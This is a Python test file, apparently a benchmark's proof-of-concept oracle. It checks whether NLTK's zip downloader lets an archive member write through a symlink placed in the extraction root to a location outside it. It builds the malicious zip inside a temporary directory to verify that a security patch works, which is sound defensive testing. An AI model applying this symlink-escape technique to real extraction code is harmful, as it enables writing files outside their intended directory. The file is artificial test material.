# Tier-2 PoC oracle - NLTK CWE-22/CWE-94 (symlink-escape in downloader._unzip_iter).
# Run inside the repo:  pytest -q nltk-3468.poc.py
# Asserts the SECURITY EFFECT (a zip member is written THROUGH a symlink in the extraction
# root to a location OUTSIDE the root), NOT the maintainer's error text.
#
# NOTE: the base code is `zf.extractall(root)`; Python's own zipfile already strips plain
# "../" components, so a classic Zip-Slip member does NOT escape. The escape that actually
# fires on the vulnerable base is a write THROUGH a pre-existing symlink in the extraction
# root (the patch adds exactly this realpath/symlink-escape guard, per its docstring
# "Prevents writes through pre-existing symlinks"). base => write escapes; patched => the
# realpath check yields an ErrorMessage and skips the member, so nothing is written outside.
import os
import zipfile
import tempfile

from nltk.downloader import _unzip_iter  # package under test (base or patched tree)


def test_poc_symlink_escape():
    with tempfile.TemporaryDirectory() as tmp:
        root = os.path.join(tmp, "extract")
        os.makedirs(root)
        # An attacker-controlled directory outside the extraction root.
        outside = os.path.join(tmp, "outside_dir")
        os.makedirs(outside)
        escaped = os.path.join(outside, "pwned.txt")
        try:
            os.remove(escaped)
        except OSError:
            pass
        # A symlink that already lives in the extraction root (e.g. from a prior extract)
        # and points outside it. Extracting a member under it writes outside the root.
        os.symlink(outside, os.path.join(root, "link"))

        zip_path = os.path.join(tmp, "malicious.zip")
        with zipfile.ZipFile(zip_path, "w") as zf:
            zf.writestr("pkg/good.txt", "ok")        # control: safe member
            zf.writestr("link/pwned.txt", "evil")    # attacker: writes through the symlink

        # _unzip_iter is a generator; it must be fully consumed to run.
        list(_unzip_iter(zip_path, root, verbose=False))

        if os.path.exists(escaped):
            os.remove(escaped)
            raise AssertionError(
                "POC_EXPLOIT_SUCCEEDED: zip member escaped extraction root via symlink -> %s" % escaped
            )
        print("POC_BLOCKED: escaping member not written outside root")

        # Control: the safe member must still be extracted.
        assert os.path.exists(os.path.join(root, "pkg", "good.txt")), \
            "POC_REGRESSION: legitimate member no longer extracted"


if __name__ == "__main__":
    test_poc_symlink_escape()
